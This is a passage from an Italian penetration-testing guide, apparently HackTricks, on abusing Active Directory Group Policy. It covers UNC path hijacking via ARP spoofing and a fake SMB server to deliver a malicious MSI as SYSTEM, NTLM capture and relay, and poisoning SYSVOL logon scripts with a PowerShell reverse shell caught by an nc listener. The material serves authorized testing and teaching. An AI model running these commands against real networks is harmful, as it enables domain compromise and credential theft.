6. Fornisci il percorso/nome file previsto da un server SMB controllato dall'aggressore (ad esempio `smbserver.py`) e attendi la normale elaborazione dei criteri.

Esempio di raccolta di `SYSVOL` e correlazione dei GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Collega il GPO esistente all'unità organizzativa di destinazione:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Dirottamento UNC dell'installazione software -> SYSTEM

Se il GPO collegato distribuisce un MSI da un percorso UNC, il client lo scaricherà durante l'**avvio del computer** e lo installerà come **`NT AUTHORITY\SYSTEM`**. Falsificando l'host indicato e fornendo un MSI malevolo con lo **stesso percorso/nome della condivisione**, puoi trasformare `WriteGPLink` in un'esecuzione di codice SYSTEM **senza modificare SYSVOL**.

Vincoli importanti:

- **Il tempismo è importante**: il nuovo collegamento viene rilevato all'aggiornamento dei criteri (in genere ogni ~90 minuti), ma **Installazione software** viene normalmente attivata al **riavvio**.
- Windows Installer tiene generalmente traccia della distribuzione usando il **`ProductCode`** del pacchetto. Se il prodotto è già installato, la distribuzione potrebbe essere ignorata.
- Per evitare che il programma di installazione rifiuti il pacchetto MSI contraffatto, modifica i suoi **`ProductCode`** e **`PackageCode`** affinché corrispondano a quelli del pacchetto legittimo previsto dal GPO.
- I vecchi file di annuncio `.aas` potrebbero rimanere in `SYSVOL`, quindi verifica che la distribuzione risulti ancora attiva prima di farvi affidamento.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Dirottamento UNC della mappatura di unità -> acquisizione NTLM / relay WebDAV

Le mappature delle unità GPP in `Drives.xml` fanno sì che gli utenti si autentichino al percorso UNC configurato durante l'accesso o la riconnessione. Se falsifichi l'host indicato, puoi acquisire **NetNTLMv2**. Se si fa fallire deliberatamente SMB, Windows potrebbe riprovare tramite **WebDAV**, inviando **NTLM su HTTP**, che offre molta più flessibilità per i relay verso **LDAP(S)**, **AD CS** o **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Dirottamento UNC degli script di accesso/avvio

Lo stesso schema si applica agli script ospitati su UNC individuati in `SYSVOL`:

- Gli **script di accesso** vengono normalmente eseguiti nel contesto dell'**utente** .
- Gli **script di avvio** vengono normalmente eseguiti nel contesto del **computer / SYSTEM** .

Se il percorso dello script punta a un nome host falsificabile, reindirizza l'host UNC e fornisci contenuti sostitutivi per lo script dalla posizione prevista.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Avvelenamento degli script di accesso in SYSVOL/NETLOGON

I percorsi scrivibili in `\\<dc>\SYSVOL\<domain>\scripts\` o `\\<dc>\NETLOGON\` consentono di manomettere gli script di accesso eseguiti al login degli utenti tramite GPO. Ciò permette l'esecuzione di codice nel contesto di sicurezza degli utenti che effettuano l'accesso.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Individuare gli script di accesso
- Esamina gli attributi degli utenti per individuare uno script di accesso configurato:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Esplora le condivisioni del dominio per individuare collegamenti o riferimenti agli script:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Analizza i file `.lnk` per risolvere le destinazioni che puntano a SYSVOL/NETLOGON (un accorgimento utile per DFIR e per gli aggressori senza accesso diretto ai GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound mostra l'attributo dello script di accesso `scriptPath` dell'oggetto utente, se presente. Gli script di accesso configurati tramite GPO sono un riferimento ai criteri separato, quindi esamina anche il GPO applicabile.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Verificare l'accesso in scrittura (non fidarti degli elenchi delle condivisioni)
Gli strumenti automatizzati possono mostrare SYSVOL/NETLOGON come di sola lettura anche quando l'ACL NTFS del singolo script è diversa. Inizia con un'ispezione in sola lettura del file e della directory padre; le ACE Allow corrispondenti restano possibili candidate, perché contano l'accesso effettivo tramite SMB e NTFS, le ACE Deny e il token corrente:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Un test di scrittura autorizzato deve riguardare una destinazione specifica ed essere reversibile, con lo script originale salvato e ripristinato. Non sovrascrivere uno script di accesso funzionante solo per verificare l'accesso: una scrittura riuscita può essere eseguita al successivo accesso di un utente.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Compromettere uno script di accesso VBScript per ottenere RCE
Aggiungi un comando che avvii una shell inversa PowerShell (generala su revshells.com) e mantieni la logica originale per evitare di interrompere le funzioni aziendali:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Avvia un listener sul tuo host e attendi il prossimo accesso interattivo:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- L'esecuzione avviene con il token dell'utente che effettua l'accesso (non SYSTEM). L'ambito è il collegamento GPO (OU, sito, dominio) a cui si applica lo script.
- Al termine, ripristina il contenuto e i timestamp originali.


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Abuso di ACL/ACE di Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Account privilegiati e privilegi dei token](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Aggiornamento sui percorsi di attacco ACL](https://wald0.com/?p=112)
- [4] [Enum ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Escalare i privilegi con le ACL in Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Ricerca di privilegi di Active Directory e account privilegiati](https://adsecurity.org/?p=3658)
- [7] [Costruttore ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Operazioni su attributi AD/UAC da Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (appartenenza ai gruppi)](https://www.samba.org/)
- [10] [HTB Puppy: abuso di ACL AD, cracking di KeePassXC Argon2 e decrittazione DPAPI fino all'amministratore del DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: dirottamento dei percorsi UNC GPO per l'esecuzione di codice e il relay NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: sfruttare le GPO di Active Directory tramite relay NTLM e altro](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [Una OU che fa ridere? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: sfruttamento di vettori di attacco ACL nascosti nelle unità organizzative di Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Simulare servizi legittimi di Active Directory in rete: il caso dello sfruttamento delle GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — movimento OU e abuso di ACL ereditate](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Filtro SID come confine di sicurezza tra domini? (Parte 4) - Attacco tramite GPO del sito](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Sito invisibile: enumerare e attaccare i siti di Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Ambito dei criteri di gruppo in Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
